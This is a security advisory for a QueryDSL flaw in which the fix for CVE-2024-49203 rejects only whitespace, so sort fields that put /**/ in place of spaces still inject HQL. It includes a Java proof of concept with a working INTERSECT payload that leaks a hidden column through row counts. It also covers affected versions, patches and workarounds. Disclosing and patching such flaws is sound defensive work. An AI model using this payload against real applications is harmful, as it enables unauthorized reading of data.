---
title: 'PathBuilderValidator.DEFAULT refuses only property names containing whitespace, so the CVE-2024-49203 payload still injects with /**/ in place of its spaces'
summary: QueryDSL's fix for CVE-2024-49203 only refuses spaces, so a sort field with /**/ in place of them still injects HQL and can read data the query never selected.
ghsa: GHSA-3rx4-26mp-6828
repo: OpenFeign/querydsl
severity: high
cvss: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:L
score: 8.2
cwes: [CWE-89, CWE-184, CWE-564]
ecosystem: maven
packages:
  - { name: 'io.github.openfeign.querydsl:querydsl-core', affected: '< 5.1.2', patched: 5.1.2 }
  - { name: 'io.github.openfeign.querydsl:querydsl-core', affected: '>= 5.2, < 5.6.3', patched: 5.6.3 }
  - { name: 'io.github.openfeign.querydsl:querydsl-core', affected: '>= 6.0, < 6.12.2', patched: 6.12.2 }
  - { name: 'io.github.openfeign.querydsl:querydsl-core', affected: '>= 7.0, < 7.8.1', patched: 7.8.1 }
  - { name: 'io.github.openfeign.querydsl:querydsl-core', affected: '= 8.0-alpha2' }
  - { name: 'io.github.openfeign.fluentq:fluentq-core', affected: '= 8.0-alpha2' }
  - { name: 'com.querydsl:querydsl-core', affected: '<= 5.1.0' }
fixes:
  - https://github.com/OpenFeign/querydsl/commit/05c3375b0d9547d50d4c8a197f5574d8e16e2cf1
  - https://github.com/OpenFeign/querydsl/commit/3bc982ccf4980a824e1dd490bc1d9df99702e265
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: eliteaja11-dev, role: reporter }
  - { login: Sengtocxoen, role: reporter }
  - { login: velo, role: remediation_developer }
timeline:
  - { date: 2026-10-24, event: reported }
  - { date: 2026-11-26, event: patched }
  - { date: 2026-11-26, event: released, note: '7.8.1, 6.12.2, 5.6.3 and 5.1.2' }
  - { date: 2026-11-26, event: published }
links:
  - { label: 'Our report, published as a duplicate (GHSA-h58q-2qph-4pw8)', url: 'https://github.com/OpenFeign/querydsl/security/advisories/GHSA-h58q-2qph-4pw8' }
---

## Summary

querydsl-jpa builds the ORDER BY clause by concatenating a `PathBuilder` property name straight into the HQL string, with no quoting. The fix for CVE-2024-49203 (GHSA-6q3q-6v5j-h6vg) guards this by rejecting any property that contains whitespace, but Hibernate's HQL parser treats a `/**/` block comment as whitespace. A property that uses `/**/` in place of every space passes the check and injects arbitrary HQL into the ORDER BY clause, so the dynamic-sort pattern shown in the CVE-2024-49203 advisory is injectable again. Your security policy lists code injection as in scope.

## Proof of concept

Run against the published `io.github.openfeign.querydsl:querydsl-jpa:7.7` with `hibernate-core:7.4.13.Final` and H2. Table `TestEntity(id, name, secret)` holds one row whose `secret` is `TOPSECRET`.

```java
PathBuilder<TestEntity> test = new PathBuilder<>(TestEntity.class, "test");

// The CVE-2024-49203 guard still rejects a sort term with whitespace:
test.get("name INTERSECT SELECT 1");   // throws IllegalStateException: Unsafe due to CVE-2024-49203

// Replace every space with /**/ and the same guard passes it through:
String sort = "name/**/INTERSECT/**/SELECT/**/t/**/FROM/**/TestEntity/**/t"
            + "/**/WHERE/**/t.secret/**/LIKE/**/'T%'/**/ORDER/**/BY/**/t.id";
List<TestEntity> rows = new JPAQuery<TestEntity>(em)
        .from(test)
        .orderBy(new OrderSpecifier(Order.ASC, test.get(sort)))
        .fetch();
```

The generated query is `select test from TestEntity test order by test.name INTERSECT SELECT t FROM TestEntity t WHERE t.secret LIKE 'T%' ORDER BY t.id asc`. The INTERSECT filters the result on another row's `secret`, so the returned row count answers the attacker's guess: `LIKE 'T%'` returns 1 row, `LIKE 'A%'` and `LIKE 'Z%'` return 0. The trailing `ORDER/**/BY/**/t.id` absorbs the `asc` that `OrderSpecifier` appends.

## Impact

An attacker who controls the sort field can read columns and rows the query never selected, one predicate at a time, and can force expensive queries. This is the same weakness and impact as CVE-2024-49203; the whitespace check added to mitigate it only stops payloads that use ASCII whitespace, not ones that substitute `/**/`. Validating the property against an identifier allowlist (for example `[A-Za-z0-9_.$]+`) rather than only rejecting whitespace would close it.

## Patches

`PathBuilderValidator.DEFAULT` now accepts only `.`-separated Java identifiers, so every `PathBuilder.get*(String)` entry point rejects these payloads. Fixed in `querydsl-core` 5.1.2, 5.6.3, 6.12.2 and 7.8.1; import the matching `querydsl-bom` or pin `querydsl-core`. `8.0-alpha2` is affected and the fix ships with the next 8.0 pre-release. The `apt-one-jar` and `apt-hibernate-one-jar` classifier jars of `querydsl-jpa` embed `querydsl-core` classes; keep them on the annotation processor path only.

## Workarounds

Create `PathBuilder` with `PathBuilderValidator.FIELDS` or `PathBuilderValidator.PROPERTIES`, or map user supplied sort keys to a server side allowlist of typed paths.
